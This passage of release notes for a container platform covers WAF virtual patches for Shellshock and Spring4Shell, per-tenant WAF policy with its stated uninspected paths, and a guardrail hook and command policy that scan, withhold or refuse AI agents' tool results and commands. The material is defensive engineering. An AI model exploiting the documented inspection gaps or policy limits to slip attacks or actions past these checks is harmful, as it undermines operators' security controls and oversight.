  MCP tool accepted some oversized values, such as `213504d`, and created a patch
  that lapsed within an hour. Any lifetime above 90 days is now an error.
  To check patches created earlier, `containarium waf patch list --all` shows
  each one's real expiry.
- **Shellshock and Spring4Shell virtual patches match more forms** (#4131, part
  of #4105). Both now read the raw query string, and Spring4Shell the raw form
  body too, so a parameter after the WAF engine's limit of 1000 parsed
  parameters is still inspected. Shellshock also reads query parameters
  separated by `;`. Spring4Shell reads a multipart field name on a folded header
  line, or after a parameter that holds an encoded line break. The Spring4Shell
  multipart rule now runs only on multipart requests. The Shellshock body rule
  no longer refuses common source code such as `f = () {` or a method with a
  quoted name. Both rules first run a cheap literal check, so ordinary bodies cost
  far less CPU on the proxy. `waf patch get` and the runbook now say exactly what
  each rule reads, decodes and refuses on purpose.

## [0.148.0] - 2026-12-07


### Added

- Exec allow list for a box: `containarium security file-policy set --container
  <box> --exec-allow PATH` lets it run only the named programs and their loader
  and libraries, each pinned by SHA-256. A copy of a listed program is refused,
  including through the dynamic loader, and listed files cannot be written. It
  needs the same two opt-ins as the deny list to refuse anything, and does not
  stop an allowed shell or interpreter running a script (#4009).
- **Per-tenant WAF policy: API, CLI and MCP tools, not yet applied to any
  traffic** (#4061, part of #662). `containarium waf set|get|list|status|delete`
  (REST under `/v1/waf-policies`) stores a tenant's WAF opt-in: mode (off,
  detect, block), failure mode, ingress and intra-tenant port selection,
  paranoia level and excluded rule ids. All operations are admin-only and use
  the `network-policy:read` and `network-policy:write` scopes. Nothing reads the
  stored policy yet: no request is inspected or blocked, and `waf status`
  reports a requested plane as not applied. The MCP server gains
  `set_waf_policy`, `get_waf_policy`, `list_waf_policies`, `get_waf_status` and
  `delete_waf_policy`.
- **One guardrail engine per tenant per host** (#4065). `--guardrail-hook-engine-host-socket '/run/containarium-engines/{tenant}.sock'` lets the daemon attach an Incus proxy socket from each hook-on box to its own tenant's engine on the host, instead of one engine process inside every box. The box reaches only its own tenant's engine, a box with no usable tenant or whose tenant's engine is not on the host is reported not covered with the reason, and switching the hook off removes the device and the socket file. The hook is installed even while the engine is absent (it then denies every call); the engine's socket path must be root-owned, not writable by others, and accepting connections, or the box is reported not covered. A conflicting flag makes the daemon refuse to start. Off by default. New client methods `EnsureProxyDevice` and `RemoveDevice`.
- **`containarium waf serve`, the in-host WAF process** (#4067). A separate
  process with Coraza and the OWASP CRS that inspects every HTTP/1.x request on a
  steered connection, request bodies up to 128 KiB. HTTP/2 (including cleartext
  gRPC) passes through uninspected, and gRPC-Web bodies are not inspected.
  Nothing steers traffic to it yet, so it protects nothing on its own. The server
  binary now links the rule engine and rules and is larger.
- **Ingress WAF matches are in the audit log** (#4082, part of #662). A request
  the ingress WAF blocked is recorded as `network_policy.waf_block`, one it only
  detected as `network_policy.waf_detect`, with the tenant, hostname, rule ids
  and a request count. No URI, header or body is stored. The daemon reads them
  from the managed ingress Caddy's journal every 15 seconds.
- **The WAF now inspects box-to-box traffic within a tenant** (#4084, #662).
  With the network-policy enforcer running, `containarium-waf.service` started
  and a tenant policy listing `--intra-port` ports, new connections between that
  tenant's boxes to those ports go through the in-host WAF. `--failure-mode`
  says what happens when it cannot inspect; a blocking tenant also drops a box
  that gets around the WAF, including one whose address the host does not know
  (#4093). Other ports, other tenants and
  cross-tenant traffic are untouched. See
  `docs/security/VIRTUAL-PATCHING-TIER3.md` for what is not covered.

### Changed

- **Breaking: the guardrail hook stops the turn for a tool result the
  engine could not scan** (#3993). `PostToolBatch` is the last hook before
  tool results are sent and the only one that can stop them, so it now
  decides, where it used to only record. A result the engine could not scan
  goes out only as the hook's own replacement (the notice
  `[guardrail: this text was not scanned, so it was withheld; ref ...]`,
  alone or with text the engine scans clean at `PostToolBatch`); anything
  else stops the turn. This includes the case with no engine configured,
  where `guardrail hook` now stops the turn for a tool result that reaches
  it. Content the scanner does not scan (see *What the hooks do not cover*
  in `docs/architecture/guardrail.md`) is outside this guarantee.
  `PostToolUse` requests the replacement, and only for tools whose result
  shape the hook knows; `PostToolBatch` confirms it, and if confirmation is
  not possible the turn is stopped. **An engine that fails or times out
  while a tool runs can therefore stop the turn**, and an engine failure at
  `PostToolBatch` alone can too. With the engine down at both hooks,
  results the hook cannot confirm, including those of the tools a
  replacement is requested for, stop the turn and hold the session; the
  table under *When the engine cannot scan a tool result* in
  `docs/architecture/guardrail.md` is the full list.
- **Breaking, with a healthy engine too: a value the engine finds at
  `PostToolBatch` in a result `PostToolUse` did not scan stops the turn
  and holds the session**, without `--block-on-batch-finding` (#3993).
  `PostToolUse` did not scan it when it could not, did not run, or left no
  readable note for the call. A failed command's output can be such a
  result: what a failed command produces depends on the agent and its
  settings. Such a result is sent only if the engine finds nothing in it;
  otherwise the user has to run `/clear` or start a new session to go on.
  `--wrap-failed-commands`, where the wrapper is applied, has the output
  redacted at `PostToolUse` instead, so the turn goes on.
- **Breaking: a session whose turn the hook stopped is held without
  `--block-on-batch-finding`** (#3993). It refuses every later prompt and,
  new, every later tool call, until `/clear` or a new session. The flag now
  only widens what stops a turn, to any value found at `PostToolBatch`. The
  hold is per session id and is removed after 30 days unused; `/clear`
  starts a new one.
- `PostToolBatch` sends a tool result to the engine whatever its size;
  `--full-scan-max-bytes` now limits `InstructionsLoaded` only. A batch the
  engine cannot finish within `--batch-budget` stops the turn (#3993).
- Hook records for a tool result the engine could not scan are written at
  `PostToolBatch`, where the outcome is known (#3993). `PostToolUse` no
  longer writes `NOT_SCANNED_WITHHELD`, `NOT_SCANNED_PARTLY_WITHHELD` or
  `NOT_SCANNED_DELIVERED`; it writes the new `NOT_SCANNED_PENDING`, which
  says what was asked for. `PostToolBatch` then writes
  `NOT_SCANNED_WITHHELD` (the replacement was sent in the result's place),
  `NOT_SCANNED_PARTLY_WITHHELD` (it was, with numbers, type tokens or the
  agent's own framing around it, which the engine scanned on their own at
  `PostToolBatch` before they were sent) or the new
  `NOT_SCANNED_TURN_STOPPED` (the turn was stopped before the result was
  sent). When a batch stops the turn, no call of it is recorded as
  withheld. `NOT_SCANNED_DELIVERED` is now written only for an instruction
  file, which cannot be stopped. `GuardrailHookRecord` has a new
  `tool_use_id` field that ties the rows of one tool call together. The
  state directory has a new `calls/` directory of per-call notes, which
  hold no text.
- **The ingress WAF is now applied per tenant** (#4069, part of #662). A tenant
  whose WAF policy selects ingress gets the OWASP CRS on its HTTP routes, in
  detect or block mode; other tenants' routes are unchanged. A blocking
  tenant's gRPC route, which cannot be inspected, answers 503 until an admin
  exempts it. Where a route cannot be inspected for another reason (no WAF
  module, a rejected config) the
  policy's failure mode applies: `open` serves it uninspected, `closed` with
  `block` answers 503. Only an admin can take a route out of inspection, with the
  new `ingress_exempt_hosts` policy field (`waf set --exempt-host`). The first
  128 KiB of a request body are inspected; past that `closed` rejects with 413,
  and `open` passes the rest, without inspecting large JSON or XML bodies at all.
  `waf status` lists each route's state and the uncovered paths, `ingress_waf`
  gains `UNPROTECTED_EXEMPT` and `REFUSED`, and a route that stops being
  inspected is logged and audited as `network_policy.waf_degraded`.

### Removed

- **The daemon's built-in steering proxy is gone** (#4067), with
  `CONTAINARIUM_WAF_TPROXY_ADDR` and `CONTAINARIUM_WAF_INSPECT`, which are now
  ignored. It inspected only the first request head of a connection. A host where
  you added your own TPROXY rule pointing at that port needs the rule removed
  before upgrading, or the steered connections will fail.

### Fixed

- **Route updates replace the Caddy route in place** (#4052). An update no
  longer removes the route before adding it again, so a change Caddy rejects
  leaves the old route serving. Routes with the ingress WAF handler are now
  read back correctly (no rewrite on every sync, gRPC still recognised), and
  turning the ingress WAF on or off now reaches routes that already exist.
- **The ingress WAF can now actually be switched on** (#4053). The Caddy
  release asset and the source-build fallback include `coraza-caddy` (with the
  OWASP CRS), and the WAF handler loads its embedded rules. On a Caddy without
  the module, routes are served without the WAF and the daemon logs a warning
  instead of failing to program them. An already-installed Caddy is not
  replaced automatically. **Routes declared gRPC get no WAF handler and are not
  protected**, including other HTTP requests sent to the same hostname; the
  daemon logs it, and `containarium route list`, the route API and the
  `list_routes` MCP tool report each route's `ingress_waf` status. On HTTP
  routes the WAF allows `PUT`, `PATCH` and `DELETE` on top of the OWASP CRS
  defaults. Request content types outside the CRS defaults (for example
  `text/plain`, `application/octet-stream` or gRPC-Web) are rejected when
  blocking.
- A tenant's guardrail engine that is merely down (a restart, a crash) no longer detaches its boxes from it (#4066 follow-up): the box keeps its device and is served as soon as the engine is back; only a label change or a socket path that cannot be trusted detaches. Switching the hook off for a box whose hook is already off removes a leftover engine device, and the shared-engine integration test fails instead of skipping.

### Security

- Dataset, tenant and box names in `zfscrypt` errors, and in the key-rotation and
  encrypted-migration refusals, are now quoted, so a control character in a name
  cannot forge a log line. The `zfs` command's own error text is still shown as
  it was (#4044).
- **Control-plane connections that leave a host are now encrypted by default** (#4051, part of #3340). The sentinel calls backends over TLS verified against the pool's peer CA; a daemon refuses plain http to sentinel-discovered peers (including the peer terminal); the console router refuses to start in plaintext on a non-loopback address; a `--server` or web UI endpoint without a scheme means `https://`; and the cloud actuation client refuses an `http://` control plane. Loopback and tunnel hops are unchanged. Static `--peers` and the daemon's REST listener are not changed.
  **Upgrade note, before you upgrade:**
  - Sentinel and backends: set `CONTAINARIUM_CA_KEY_FILE` on the sentinel, and `CONTAINARIUM_SENTINEL_URL`, `CONTAINARIUM_SENTINEL_AUTH_SECRET` and (for `https://`) `CONTAINARIUM_SENTINEL_CA_FILE` on each daemon; upgrade the daemons first, then the sentinel. If the in-fleet daemon's `--backend-id` differs from `--spot-vm`, set `--backend-tls-name`. Without certificates, set `CONTAINARIUM_BACKEND_INSECURE_HTTP=1` on the sentinel, or certificate and SSH key sync stop.
  - Daemons with sentinel-discovered peers and no peer certificates: set `CONTAINARIUM_INSECURE_PEER_HTTP=1`.
  - Console router without a certificate: set `--console-router-tls-cert` and `--console-router-tls-key`, or `CONTAINARIUM_CONSOLE_ROUTER_INSECURE_PLAINTEXT=1`; otherwise the sentinel does not start.
  - CLI, scripts and web UI that name a plaintext server without a scheme: write `http://`, or set `CONTAINARIUM_ALLOW_PLAINTEXT_FALLBACK=1` (web UI: `localStorage` key `containarium.allowPlaintextFallback`).
  - An `http://` cloud control plane off this host: add `insecure: true` to `cloud.yaml`.
  - Terraform module: the plaintext opt-out is written for you until both `enable_peer_mtls` and `sentinel_ca_cert_pem` are set (override with `sentinel_backend_insecure_http`). A module pinned to an older release than your binary writes no opt-out.

### Upgrading

- **`CONTAINARIUM_WAF_INGRESS=1` no longer protects every route** (#4069). It now
  only makes the ingress WAF available on the host. A host that relied on it
  loses WAF inspection on every route at upgrade until each tenant opts in:
  `containarium waf set <tenant> --mode detect --ingress` (or `--mode block`,
  which also needs `CONTAINARIUM_NETWORK_POLICY_ENFORCE=1`). WAF policies stored
  before this release take effect at upgrade; check `containarium waf list`
  first. On an armed host, a `block` policy now answers 503 on that tenant's
  gRPC routes until they are exempted (`waf set --exempt-host`), and with failure
  mode `closed` on any other route that cannot be inspected.
- **Stored `intra_tenant_ports` take effect on upgrade** (#4084). They were
  stored and ignored before. Start `containarium-waf.service` first: without it
  a tenant with `--mode block --failure-mode closed`, on a host with
  `CONTAINARIUM_NETWORK_POLICY_ENFORCE=1`, has new box-to-box connections to
  those ports refused. With `--mode block` and either failure mode, a box with
  no static `ipv4.address` and no DHCP lease the host can confirm cannot reach
  those ports (#4093). `containarium waf serve` now rejects a
  `--heartbeat-interval` above 2.5s.

### Documentation

- **Ingress WAF: measured overhead and a runbook** (#4083, part of #662).
  Routes that did not opt in cost the same as on a stock Caddy while flagged
  traffic is light, but an inspected request body costs several milliseconds of
  CPU per KiB, and a few concurrent large uploads to an opted-in tenant slow
  every route on the same ingress. Read
  `docs/security/INGRESS-WAF-OVERHEAD.md` before enabling it.
- **In-host WAF: measured overhead and a runbook** (#4091, part of #662).
  `docs/security/INHOST-WAF-RUNBOOK.md` says how to enable
  `containarium-waf.service`, which no installer does;
  `docs/security/INHOST-WAF-OVERHEAD.md` has what steering costs flagged and
  unflagged box-to-box traffic. The Tier 3 design pages now describe what was
  built and its known limits.

## [0.147.0] - 2026-12-07


### Security

- **The daemon's peer-PKI bootstrap now authenticates the sentinel** (#3963). The bootstrap used to call the sentinel with certificate verification off, so on the wire the response (the daemon's leaf private key and the CA it trusts from then on) was protected by nothing but who answered. Over `https://` it now verifies the sentinel against its CA certificate, delivered out of band in `CONTAINARIUM_SENTINEL_CA_FILE`, accepts only the sentinel's server-only certificate, and refuses a response CA that is not that CA. **Upgrade step:** a daemon using an `https://` sentinel URL must be given the CA file first (`containarium pki ca-cert --key <ca.key>` prints it); without it the bootstrap is refused and the peer pool stays on plain HTTP, as with any bootstrap error. A plain `http://` sentinel URL is unchanged. See `docs/security/PEER-BOOTSTRAP-THREAT-MODEL.md`.
- **The network-policy enforcer now isolates core services from boxes**
  (#2082). On an armed host a box reaches the platform's core services only on
  the ports they are meant to serve (the proxy's 80/443 and the telemetry
  collector's 4317/4318); anything else is a cross-tenant deny, dropped when
  the daemon is armed and the tenant's mode is `enforce`, logged otherwise. A
  core address whose port rules cannot be written is left untagged (judged by
  the egress allow-list) until they can. Those four ports are reachable even
  when a tenant's egress allow-list does not list the address. Rebuild a
  custom `netpolicy.bpf.o`: with an older object core services stay untagged.
- **SSH clients now prefer hybrid post-quantum key exchange and no longer offer SHA-1 exchanges where the policy applies** (#3959). `containarium ssh-config` (and the matching MCP tool) writes a `KexAlgorithms` line into each generated `Host` block that lists `mlkem768x25519-sha256` and the sntrup761x25519-sha512 hybrid first, then classical fallbacks, and only names the local `ssh` reports (an unknown name would make OpenSSH reject the whole config). If `ssh -Q kex` fails or reports none of those algorithms, the `KexAlgorithms` line is left out and the client's own configuration decides the exchange. Generated blocks also set `ForwardAgent no`. The Go SSH clients used by the MCP exec tool and the runner installer try ML-KEM first and drop `diffie-hellman-group14-sha1`. A server that offers only SHA-1 key exchange is refused by those Go clients, and by OpenSSH clients that use the generated line. Server-side sshd configuration is unchanged; a box image whose SSH server lacks hybrid exchange (the agent-box image, #3961) still negotiates classical key exchange. See `docs/security/SSH-PQ-CRYPTO-INVENTORY.md`.
- **The agent-box image's SSH server now offers hybrid post-quantum key exchange and no SHA-1 exchange** (#3961). The image's base moved to Debian trixie (dropbear 2025.89). SHA-1 `ssh-rsa` signatures are also no longer accepted by that server, so a client connecting to a box directly needs `rsa-sha2-*` or ed25519. Boxes running an older image keep the old server until re-created.
- **Per-OS server-side sshd KEX policy is now captured and documented** (#3962). Ubuntu 24.04 (OpenSSH 9.6) is verified with `sshd -T` / `ssh -Q kex` output; Rocky/RHEL 9 is marked unverified with a capture procedure. No sshd configuration changed. See `docs/security/SSHD-KEX-POLICY-BY-OS.md`.
- **`StartEgressProxy` only relays to the caller's own `ssh -R` listener**
  (#3967). The daemon now checks that the named host-loopback port is held by
  the box's host account, the account its SSH sessions run as, and refuses
  any other port: another box's tunnel, a daemon port, or a port with nothing
  on it. Every relayed connection is checked again after the dial, so once the
  box's session drops its listener, whatever takes the port next is never
  relayed to. `containarium egress-via-client` is unchanged.
- **Agent and box-run errors no longer pass raw line breaks or terminal escapes into logs** (#3984, part of #3787). Errors from agent skill and crew runs (including the error text an in-box agent or a peer agent reports back), the crew run store, run checkout sweeps and restores, process kill and release actions, recipe port conflicts, notification secrets and ZAP report requests now quote the tenant-controlled value, so a name or reply holding a newline or an ANSI escape can no longer forge a log line or drive a terminal that tails the log. Multi-line command stderr and serve-log tails are unchanged.
- **Encryption and storage errors now quote the names they print** (#3985, part of #3787). The errors raised while resolving, provisioning, unlocking and recording a box's encrypted storage, offboarding a tenant's storage, preparing and adopting an encrypted migration, rotating a key and naming a snapshot's pool now quote the box, tenant, pool and dataset names, so a name holding a newline or an ANSI escape can no longer forge a log line or drive a terminal through the text these errors add.
- **Errors about boxes, peers, routes and DNS names no longer pass raw line breaks or terminal escapes into logs** (#3986, part of #3787). The container and cloud actuator errors (create, start, stop, delete, tenant-label stamp), the resize, disk cleanup and collaborator errors that name a user or echo a peer's reply, the migration pre-flight and adopt errors, the passthrough route delete error, the DNS lookup errors and the image digest verification errors now quote the tenant-controlled value, so a name or reply holding a newline or an ANSI escape can no longer forge a log line or drive a terminal that tails the log.
- **Errors that name a box or echo a peer reply no longer pass raw line breaks or terminal escapes into logs** (#3987, part of #3787). The scan-trigger errors ("cannot trigger scan", "failed to enqueue scan") and the peer create-forward error ("peer returned status") now quote the box name, the peer's failure reason and the peer's response body, so a name or reply holding a newline or an ANSI escape can no longer forge a log line or drive a terminal that tails the log.
- CI now fails on a new unquoted `%s` in a `fmt.Errorf` under `internal/server`
  or `internal/gateway`, so a tenant-controlled value cannot reach a log line
  unescaped again unnoticed. Each remaining use is listed with its reason (#3988).
- Managed toolchains: a reviewed, expiring exception for CVE-2026-140229
  (memory-exhaustion denial of service in the `tar` bundled inside the pinned
  npm; no npm release carries a fix yet). It expires on 2027-01-01 with the
  other bundled-`tar` entries (#3887).

### Added

- **`containarium sentinel sshpiper-unit-repair` fixes a sentinel left on the 30 s login grace by a binary-only rollout** (#3125). It adds `--login-grace-time 90s` to the existing sshpiper unit (or raises a value below 70 s), keeps every other flag, runs `systemctl daemon-reload`, and with `--restart` restarts sshpiper so the running command line shows the flag. Idempotent. The `ssh-authz-plugin` stale-unit warning now names this command.
- **A command run can pin a caller-authored script so it is not refused as a whole** (#3707). `command_policy.pinned_command_sha256` takes the lowercase hex SHA-256 of the run's `command`. When the text the run is about to execute hashes to it, that top-level text is not decided (a script with a shell function, `${v%%.*}` or `git -c` is otherwise refused before any allowlist or level applies); its `START` and `END` events carry the new class `PINNED_SCRIPT` and `pinned_script_sha256`. A hash that does not match is decided as without the field, and a run with no hash is unchanged; only the outer text is exempt. A daemon advertises `box_run_pinned_script`.
- **A one-off approved command can be allowed by its exact argv** (#3708). `command_policy.exact_allow` takes argv arrays whose elements are literal strings (no glob, no whitespace splitting), so `python3 -c "print(1)"`, `git commit -m "fix bug"` and an argument containing `*` are each allowed as exactly that command and nothing wider. It is single-use, so it applies to a command run (`command`) only and is `INVALID_ARGUMENT` for an engine run. It is checked after the hard denies, the effect guards and the `deny` entries, which still refuse a command an entry matches. The allowed command's events carry the new audit class `EXACT_ALLOWED`. A daemon advertises `box_run_exact_allow`; an older daemon ignores the field, so check `SystemInfo.capabilities` first.
- **Guardrail scans name their tenant** (#3764). `GuardrailScanRequest`
  carries a `tenant_id`: the model gateway sets the tenant its token was
  minted for, and the in-box hook and `guardrail scan` / `guardrail apply`
  leave it empty (single-tenant). Engines that ignore unknown fields need no
  change. The guardrail design doc states what an engine shared by several
  tenants must do: authenticate the caller with a mutual TLS client
  certificate, refuse a `tenant_id` the caller may not use, and key any
  state it keeps by `tenant_id`.
- **`BUILD_TOOLS` runs can run Python tests** (#3788). `pytest` and
  `python3 -m pytest`, bare or with arguments, are now allowed at `BUILD_TOOLS`
  and `FULL_SUDO`; `python3 -c`, `python3 script.py`, `python3 -m pip` and bare
  `python3` remain refused, and nothing changes at `NONE`. pytest must already
  be on the box. The run wrapper's tool report now lists `pytest`.
- **`SHELL` tool-access level, and one retry after a refused command** (#3801). `containarium tool-access set <box> shell` (enum `BOX_TOOL_ACCESS_SHELL`, stored as `shell`) lets a policed run use any shell command without sudo; the hard denies, effect guards and audit are unchanged, and `build_tools` stays the default. Separately, at every level the first command of an engine run that is only refused as "not allowed" or "cannot be checked" now returns the refusal to the model once and the run continues; the second such refusal ends it, as before. Hard denies, guards and `deny` entries still end the run at once; `REFUSE_CONTINUE` and command-mode runs are unchanged.
- **`ListFindings` reads every finding, one page at a time** (#3937). `ListFindingsRequest.page_token` and `ListFindingsResponse.next_page_token` page through a tenant's findings past the 200-row maximum of one call. Findings are ordered by `last_seen`, then by id, both newest first, so the order is stable across pages even when findings were seen at the same instant, and an empty `next_page_token` means nothing matching the filters follows. The token holds only a position, so the tenant rule still applies on every page, and a malformed token is `INVALID_ARGUMENT`. A request without a token reads the same first page as before, and `limit` is unchanged (default 50, maximum 200). `containarium security findings` takes `--page-token` and prints the token for the next page; the MCP `list_security_sentry_findings` tool takes `page_token` and returns `nextPageToken`.
- **The eBPF watchers are observable** (#3940). A daemon with
  `CONTAINARIUM_THREAT_SENTRY=1` and no eBPF object configured now logs a
  warning at startup naming `CONTAINARIUM_NETWORK_POLICY_BPF_OBJECT`, and
  `containarium doctor` reports the same. New metrics:
  `threat_sentry_state`, `threat_sentry_watcher_available` and
  `threat_sentry_watcher_events_lost_total`.
- **`containarium guardrail redact`: text in, redacted text out** (#3948).
  It reads stdin or a file and writes the text with every finding replaced
  by a one-way placeholder such as `[PHONE_US#1]`. `--engine` names the
  detection engine on this machine (a unix socket or a loopback address) and
  is required: there is no default engine. `--json` returns typed per-kind
  counts and the engine id and version. `--kind` chooses the kinds to strip.
  `--block` names kinds that refuse the whole text: the exit status is 3 and
  nothing is written to stdout. Redaction fails closed: if the engine cannot
  be reached, returns an error, or still finds something after redaction,
  the exit status is 1 and nothing is written. Text shaped like a
  placeholder is not exempt from scanning. Text with no findings is written
  back byte for byte, and redacting redacted text changes nothing.
  `containarium guardrail engine serve` serves the same code as the new
  `GuardrailRedactService.Redact` RPC on the engine's unix socket.
- **A guardrail record names the engine that produced it** (#3951). Each row in the hook's findings spool now carries `engine_id` and `engine_version`, as the engine reported them in the scan that produced the row. The inbound decision and the `model_gateway.inbound_block` audit entry carry the engine version next to the id. A row from a scan no engine answered carries neither. Nothing else changes, and no existing field moved.
- **`guardrail status` names the engine that last answered a response scan** (#3951). `GetGuardrailStatusResponse` gains `engine_id`, `engine_version` and `engine_seen_at` (additive; no existing field moved), and the command prints an `Engine:` line. The model gateway remembers the last engine that answered an inbound scan, so the value is empty until one has answered since the daemon started, and `engine_seen_at` says how stale it is. A failed scan, an answer that names no engine, and the gateway's own baseline scan are never recorded.
- **Redact text with a box's guardrail engine through the daemon** (#3969).
  `POST /v1/containers/{username}/guardrail-redact`
  (`GuardrailHookService.RedactBoxText`) and `containarium guardrail dropin
  redact <box> [file]` send text through the detection engine that box's
  guardrail hook uses and return it with every finding replaced by a
  one-way placeholder, with typed per-kind counts and the engine id and
  version. It is for a caller outside the box that must strip text before
  it stores or submits it. The box's tenant or an admin may call it; a
  scoped token needs `security:read`. A finding of a `block_kinds` kind is
  returned as a refusal with counts and no text (CLI exit status 3). The
  route fails closed: a box that is stopped, has its guardrail hook
  switched off, or whose engine cannot be reached or returns an error gets
  an error status and no text, never the input. The daemon does not log or
  store the text. With `--json`, a refused `containarium guardrail redact`
  now writes its counts to stderr as one line of JSON.
- **A box says why it last stopped, and states its TTL and auto-sleep** (#3977). `Container` gains `last_stop_reason`, a `StopReason` enum (`API_REQUEST`, `AUTO_SLEEP`, `HOLD`, or `UNKNOWN` for a stopped box the daemon did not stop itself), with its time in the existing `stopped_at`, and a derived `ttl_remaining_seconds`. The daemon records the reason in `user.containarium.stop_reason` when it stops a box and clears it on start; a box stopped before this change reports `UNKNOWN`. `containarium get` now prints `TTL: none` or `TTL: auto-delete at <time> (in <duration>)`, `Auto-sleep: off` or `Auto-sleep: on, <n>m idle`, and `Last stop: ...`. The MCP `get_container` returns the same fields (off and none included, never omitted) plus a `lifecycle` summary with the same lines, and `create_container` prints the TTL and auto-sleep lines. When a box stops does not change. A TTL still deletes a box and never stops it, so there is no TTL stop reason.
- **ZAP install state is visible** (#3978). `containarium security zap status`
  (with `--json`) and the new `zap_status` MCP tool (scope `security:read`)
  report whether OWASP ZAP is installed on the host and which version, read
  from the install so it is known while ZAP is not running. New metric
  `containarium_zap_installed{backend_id}` (1 installed, 0 missing), refreshed
  at most once a minute.
- **File-policy API contract** (#4003, design in #4002). Adds `FilePolicy`,
  `FilePolicyMode`, `FilePolicyOp` and the `GetFilePolicy`, `SetFilePolicy` and
  `StreamFilePolicyEvents` RPCs under `/v1/security/file-policy`. The RPCs are
  guarded (`security:read`; `security:write` plus admin) but answer
  `Unavailable` until the daemon side lands (#4005); nothing is enforced yet.
- **File-policy store and daemon-side watcher** (#4005, design in #4002).
  `SetFilePolicy` and `GetFilePolicy` now store and resolve a per-box policy
  (backend default plus per-container override; an unset mode never enforces),
  and an oversize policy is refused with a typed `KEY_MAP_FULL` detail. The
  watcher keeps the kernel keys in step on every reconcile pass and refuses only
  when the box policy is ENFORCE and `CONTAINARIUM_FILE_POLICY_ENFORCE=1`. The
  kernel binding is not built yet (#4013), so nothing is refused and the watcher
  reports itself unavailable.
- **File-policy CLI and MCP tools** (#4006, design in #4002). Adds
  `containarium security file-policy get|set|clear|events` and the
  `security_file_policy_get` and `security_file_policy_set` MCP tools, to read
  and write which paths a box may not open or execute.
- **File policy is proven on a real box** (#4007, design #4002). A new
  `file-policy-e2e` CI lane runs the real daemon and the embedded fmod_ret
  object on a real Incus/ZFS box and checks that a listed open, hardlink,
  rename and exec are refused in ENFORCE with the switch set, an allowed
  program still reads, a second box is unaffected, the hooks detach when the
  daemon dies, and ENFORCE without the switch only records. It also records
  `bpf_stats` per hook with the runner's kernel. `docs/security/CLAIMS.md` gains
  the matching **Opt-in, scoped** row and its not-covered list.
- **File policy can attach through BPF-LSM** (#4008, design #4002). On a kernel
  with `bpf` in its LSM list the daemon uses BPF-LSM programs that call the same
  decision function as the `fmod_ret` ones; otherwise it uses `fmod_ret` as
  before. `containarium security sentry status` prints the active one as
  `file-policy-hook:`.
- **File policy is bound to the kernel** (#4013, design in #4002). The daemon
  now loads the `fmod_ret` object embedded in the release build, attaches
  `security_file_open` and `security_bprm_check`, and keeps each box's listed
  files, allowed programs and cgroup depth in step with its policy. A box is
  refused only when its policy is ENFORCE and `CONTAINARIUM_FILE_POLICY_ENFORCE=1`
  is set; otherwise matches are only recorded. A kernel that cannot load or
  attach the programs leaves the file policy unavailable with the kernel's
  reason and refuses nothing; the other watchers keep running. The hooks detach
  when the daemon exits.
- **File-policy decision stream** (#4014, design in #4002).
  `containarium security file-policy events` now streams matched operations,
  logged or refused, with the box, the policy entry's path, and the caller's pid
  and command. A refused or recorded match also writes an audit row
  (`file_policy.deny_enforced`, `file_policy.deny_logged`), at most one per file
  per minute with the number of suppressed events in its detail. Events are
  buffered in memory only. If the kernel side is not running the stream answers
  `Unavailable` with the reason.
- **`BUILD_TOOLS` runs can build and test Java repositories** (#4035, #3972).
  The managed toolchain release now carries the Temurin 21 JDK, Maven 3.10.2
  and Gradle 9.9.3, and `mvn test`, `mvn verify`, `mvn -B test`,
  `mvn -B verify`, `gradle test` and `gradle build` are allowed at
  `BUILD_TOOLS` and above. Bare `java`, Maven's `exec:*` goals, `./mvnw` and
  `./gradlew` remain refused, and nothing changes at `NONE`.
  Host-side step: install the toolchain release matching this daemon on each
  host; until then Java commands are absent and other languages keep working.
  A deployer extra lock that provides a tool or executable named `temurin`,
  `maven`, `gradle`, `java`, `javac` or `mvn` now fails the build with a
  collision error: remove that entry.

### Changed

- A policed run at any tool-access level may now run `echo` (for example `echo done` after a chained command) instead of ending at it; redirects, pipes into writers and expansions are still refused (#3800).
- **`CONTAINARIUM_THREAT_SENTRY=1` now uses the bundled eBPF objects when `CONTAINARIUM_NETWORK_POLICY_BPF_OBJECT` is unset** (#3940), on a binary that bundles them, so the flag does what it says. An explicit setting wins, and network-policy enforcement stays opt-in through `CONTAINARIUM_NETWORK_POLICY_ENFORCE=1`. The unauthenticated `/health` also reports the sentry state and whether the exec and file-open watchers are up (state only: no reason text, no findings), so a fleet tool can see a blind host without an admin token.
- **Breaking: the gateway's no-policy baseline no longer carries detection rules** (#3955, completes #3952). With no admin guardrail policy, model responses used to be scanned against four built-in secret patterns by default. They are now scanned through the **configured inbound engine** under a fixed policy that treats a `SECRET` finding as the thing to flag (log mode) or block (block mode); what counts as a secret is the engine's call. **With no engine configured the baseline scans nothing**: `containarium guardrail status` says "Model responses are NOT scanned", the gateway counts every response under `baseline_unscanned`, and block mode refuses every response (`engine_error`) as an admin BLOCK rule does. **Configure an engine before upgrading** a daemon that relied on the default scan, and a box that relies on redaction. Detection audit entries now name the engine's id and version and are keyed by finding kind (`SECRET`) instead of `baseline.<rule>`; `GetGuardrailStatusResponse.baseline_rule_ids` is deprecated and always empty (kept so existing clients keep decoding), and `baseline_engine_configured` is added. The LOG/BLOCK switch (`guardrail baseline set`) is unchanged.
- **Go toolchain 1.27.4** (#3960). `go.mod`, every CI workflow and the image builds moved from 1.26.11; needed by the sshpiper 1.6.2 dependency bump. The box toolchain bundle's Go moved to 1.27.4 with it, and the lint gate moved to golangci-lint v2.14.0, the first release that can read Go 1.27's standard library.
- **A self-measurement that cannot be produced is logged once, not on every heartbeat** (#3970). The embedded network-policy object is already digested from the bytes the loader reads; when the measurement still fails, the heartbeat now logs one `[integrity] cannot measure: <reason>` line, logs again only if the reason changes, and logs `self-measurement recovered` once when it succeeds again.
- **A sentinel with no peer CA logs one calm line at startup** (#3971). The sentinel's 503 "peer CA not configured" answer to the peer-cert request is now a typed `ErrSentinelNoPeerCA`, and the daemon logs `[peer-pki] peer HTTPS PKI not enabled: sentinel has no peer CA; peer-to-peer calls use plain HTTP` once, with no status code or error-level repeat. `--require-peer-mtls` still refuses to start in this state.
- **File policy raises findings, shows its status and exports metrics** (#4014,
  design in #4002). A listed open or exec now raises one MEDIUM, record-only
  `THREAT_RULE_ID_FILE_POLICY_MATCH` finding per box, path, operation and
  decision per five minutes (the dry run in LOG_ONLY, the policy working when
  refused). `containarium security sentry status` prints `file-policy: ok` or
  `file-policy: unavailable (<reason>)` and calls out ring-full drops, and the
  sentry metrics gain a `file_policy` watcher series and the kernel counters
  (`threat_sentry.file_policy_events`, by kind).

### Removed

- **Breaking: with no external detection engine configured, agent work in
  boxes with the guardrail hook switched on is blocked until one is
  configured** (#3952): once the hooks run, every tool call is denied and
